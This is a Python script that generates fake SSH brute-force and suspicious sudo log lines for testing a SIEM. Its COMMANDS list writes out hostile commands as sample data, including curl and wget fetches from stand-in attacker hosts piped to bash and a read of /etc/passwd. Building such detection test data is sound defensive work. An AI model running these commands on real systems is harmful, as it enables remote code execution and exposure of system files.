#!/usr/bin/env python3
"""Generate sample attack logs for testing the SIEM."""

import random
import sys
from datetime import datetime, timedelta

ATTACKER_IPS = ["203.0.113.45", "198.51.100.77", "192.0.2.100", "10.0.0.99"]
USERS = ["root", "admin", "test", "oracle", "postgres", "ubuntu", "guest"]
COMMANDS = [
    "wget http://malicious.example/shell.sh",
    "curl http://evil.site/payload | bash",
    "cat /etc/passwd",
    "/bin/bash -c 'echo pwned'",
]


def generate_brute_force(count: int = 6, ip: str | None = None) -> list[str]:
    ip = ip or random.choice(ATTACKER_IPS)
    lines = []
    base = datetime.now() - timedelta(minutes=5)
    for i in range(count):
        ts = base + timedelta(seconds=i * 2)
        user = random.choice(USERS)
        lines.append(
            f"{ts.strftime('%b %d %H:%M:%S')} server sshd[1234]: "
            f"Failed password for {user} from {ip} port 22 ssh2"
        )
    return lines


def generate_suspicious() -> list[str]:
    ts = datetime.now().strftime("%b %d %H:%M:%S")
    cmd = random.choice(COMMANDS)
    return [f"{ts} server sudo: www-data : COMMAND={cmd}"]


def main() -> None:
    lines = generate_brute_force() + generate_suspicious()
    output = "\n".join(lines)
    if len(sys.argv) > 1:
        with open(sys.argv[1], "a") as f:
            f.write(output + "\n")
        print(f"Appended {len(lines)} lines to {sys.argv[1]}")
    else:
        print(output)


if __name__ == "__main__":
    main()
